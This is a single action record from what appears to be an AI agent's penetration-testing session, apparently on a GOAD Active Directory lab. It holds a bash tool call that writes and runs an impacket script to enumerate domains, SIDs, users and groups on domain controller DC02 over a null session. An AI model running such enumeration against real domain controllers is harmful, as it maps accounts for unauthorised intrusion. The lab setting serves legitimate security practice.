# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"修正打印错误后重跑 DC02 空会话 SAMR 枚举","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cat \u003e /tmp/goad/samr4.py \u003c\u003c'PY'\nfrom impacket.dcerpc.v5 import transport, samr\nip='192.168.56.11'\nt=transport.SMBTransport(ip,445,r'\\samr','','','')\nd=t.get_dce_rpc(); d.connect(); d.bind(samr.MSRPC_UUID_SAMR)\nresp=samr.hSamrConnect5(d, '\\\\%s\\x00'%ip, samr.SAM_SERVER_ENUMERATE_DOMAINS | samr.SAM_SERVER_LOOKUP_DOMAIN)\nsh=resp['ServerHandle']\nprint('connect OK')\ndr=samr.hSamrEnumerateDomainsInSamServer(d, sh)\nprint('--- domain entries ---')\nfor dom in dr['Buffer']['Buffer']:\n    print('  Name=%r RelativeId=%r' % (dom['Name'], dom['RelativeId']))\nprint('--- lookup + open + enumerate ---')\nfor dom in dr['Buffer']['Buffer']:\n    name=dom['Name'].rstrip('\\x00')\n    if name.lower()=='builtin': continue\n    try:\n        r=samr.hSamrLookupDomainInSamServer(d, sh, dom['Name'])\n        sid=r['DomainId']\n        print(' lookup %r -\u003e %s' % (name, sid.formatCanonical()))\n        dh=samr.hSamrOpenDomain(d, sh, domainId=sid)['DomainHandle']\n        print('  OpenDomain OK')\n        uh=samr.hSamrEnumerateUsersInDomain(d, dh, samr.USER_NORMAL_ACCOUNT)\n        users=[(u['Name'].rstrip('\\x00'), u['UserId']) for u in uh['Buffer']['Buffer']]\n        print('  users(%d): %s' % (len(users), ', '.join('%s(%d)'%u for u in users)))\n        gh=samr.hSamrEnumerateGroupsInDomain(d, dh)\n        print('  groups(%d): %s' % (len(gh['Buffer']['Buffer']), ', '.join(g['Name'].rstrip('\\x00') for g in gh['Buffer']['Buffer'])))\n    except Exception as e:\n        print('  ERR %s: %s' % (type(e).__name__, str(e)[:160]))\nPY\npython3 /tmp/goad/samr4.py 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn'","timeout":180},"identifier":"samr_raw_dc02_fix"}
```

